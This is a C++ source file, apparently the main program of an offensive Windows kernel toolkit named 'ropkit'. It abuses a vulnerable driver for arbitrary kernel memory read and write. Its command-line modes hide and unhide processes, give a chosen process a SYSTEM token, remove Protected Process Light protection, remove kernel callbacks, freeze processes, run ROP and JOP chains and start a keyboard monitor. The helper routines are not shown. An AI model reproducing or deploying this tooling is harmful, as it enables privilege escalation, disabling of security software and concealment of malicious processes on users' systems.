#include <iostream>
#include <string>
#include "global.h"
using namespace std;


int main(int argc, char** argv) {
    VulnerableDriver driver;

    kerneloffsets offsets = { 0 };
    driver.EnablePrimitives();

    if (!initoffset(driver, offsets, false)) {
        printf("offsets init failed, likely missing the attached dlls.\n");
        return 1;
    }





    UINT64 eprocesslocation = driver.GetEPROCESS();
    if (eprocesslocation == 0)
    {
        printf("Need to run as admin, you do not provide an EPROCESS struct. Finding struct now.\n");
        eprocesslocation = admineprocess(driver, offsets);
    }


    if (argc < 2) {
        printf("Call like so: ropkit.exe mode value. Curent modes:\n");
        printf("############################################################\n");
        printf("--dummy. Creates a dummy process, wip\n");
        printf("--hide pid. will hide a process given a pid using eprocesstree. unhide before u close it.\n");
        printf("--unhide pid. will fix a process hidden before. need to this before you end this process.\n");
        printf("--upgrade pid. gives u system token\n");
        printf("--upaddr address. gives u system token. req if you already hid the process. Take the token printed after hiding. \n");
        printf("--ppl pid. removes ppl and all protection from a process\n");
        printf("--read address. reads an address. \n");
        printf("--write address value. what do u think.\n");
        driver.CleanUp();
        return 1;
    }



    string mode = argv[1];
    if (mode == "dummy") {

        HANDLE getthreadHandle = createdummyThread();
        initoffset(driver, offsets, true); //if someone ever makes this faster make sure u add sleep (1000) here so the thread can suspend

        DWORD tid = GetThreadId(getthreadHandle);
        if (getthreadHandle == (HANDLE)-1)
        {
            printf("[-] Error! Couldn't create the \"dummy thread\". Error: 0x%lx\n", GetLastError());
            return 1;
        }
        printf("[+] Created the \"dummy thread\"!\n");


        UINT64 tidaddr = tidfinder(driver, tid, offsets);
        printf("tid found: %llx\n", tidaddr);

        UINT64 stackbase = stackbasefinder(driver, tidaddr, offsets);
        printf("stack base of thread: %llx\n", stackbase);

        UINT64 ntobase = offsets.NTOSKRNLbase;
        printf("nroskrnlbase: %llx\n", ntobase);

        UINT64 targetret = targetretaddress(driver, stackbase, ntobase, offsets);
        printf("target return address to overwrite: %llx\n", targetret);

        ropreturn(driver, ntobase, targetret, (UINT64)getthreadHandle, offsets);
        ResumeThread(getthreadHandle);
        printf("thread ended and it worked :) \n");
    }

    else if (mode == "hide" && argc == 3) {
        int pid = stoi(argv[2]);
        printf("[+] If you are going to upgrade token, ensure you use upaddr with the following address.\n");
        UINT64 eprocess = getprocessbypid(driver, pid, offsets); //token here too
        printf("patch by running: .\\ropkit.exe unhide %llx\n", eprocess);
        printf("or upgrade the same pid by running .\\ropkit.exe upaddr %llx\n", eprocess);
        hideprocessbypid(driver, pid, offsets); //token here too
    }


    else if (mode == "unhide" && argc == 3) {
        UINT64 addr = stoull(argv[2], nullptr, 16);
        unhidebyaddr(driver, addr, offsets);
        printf("patched! \n");
    }

    else if (mode == "upgrade" && argc == 3) {
        int pid = stoi(argv[2]);
        tokenupgrader(driver, pid, offsets);
        return 0;
    }

    else if (mode == "upaddr" && argc == 3) {
        UINT64 addr = stoull(argv[2], nullptr, 16);
        tokenupgradebyaddr(driver, addr, offsets);
        return 0;
    }

    else if (mode == "read") {
        uint64_t addr = stoull(argv[2], nullptr, 16);
        uint8_t buf[64] = { 0 };
        driver.Read((UINT64*)&buf, addr, sizeof(buf));
        for (int i = 0; i < 64; i++) {
            printf("%02X ", buf[i]);
            if ((i + 1) % 16 == 0) printf("\n");
        }
    }

    else if (mode == "write" && argc == 4) {
        UINT64 addr = stoull(argv[2], nullptr, 16);
        UINT64 val = stoull(argv[3], nullptr, 16);
        driver.Write(addr, val);
        printf("[+] Wrote %llx to %llx\n", val, addr);
    }
    else if (mode == "ppl") {
        UINT64 pid = stoi(argv[2]);
        removeppl(driver, pid, offsets);
    }
    else if (mode == "freeze") {
        UINT64 pid = stoi(argv[2]);
        FreezeProcess(driver, pid, offsets);
    }
    else if (mode == "unfreeze") {
        UINT64 pid = stoi(argv[2]);
        UnfreezeProcess(driver, pid, offsets);
    }
    else if (mode == "jop") { //this one spawns a zombie process, so i need this. dont do this on a network drive!
        argv[1] = (char*)"bot";
        driver.CleanUp();
        _execv(argv[0], argv);
    }
    else if (mode == "bot") {
        DWORD pid = stoi(argv[2]);
        UINT64 eprocess = getprocessbypid(driver, pid, offsets);
        setupjop(driver, offsets, eprocess);
    }
    else if (mode == "key") {
        RunHardwareDkomMonitor(driver, offsets);
    }
    else if (mode == "callback") {
        removecallback(driver, offsets);
    }


    driver.CleanUp();
    return 0;
}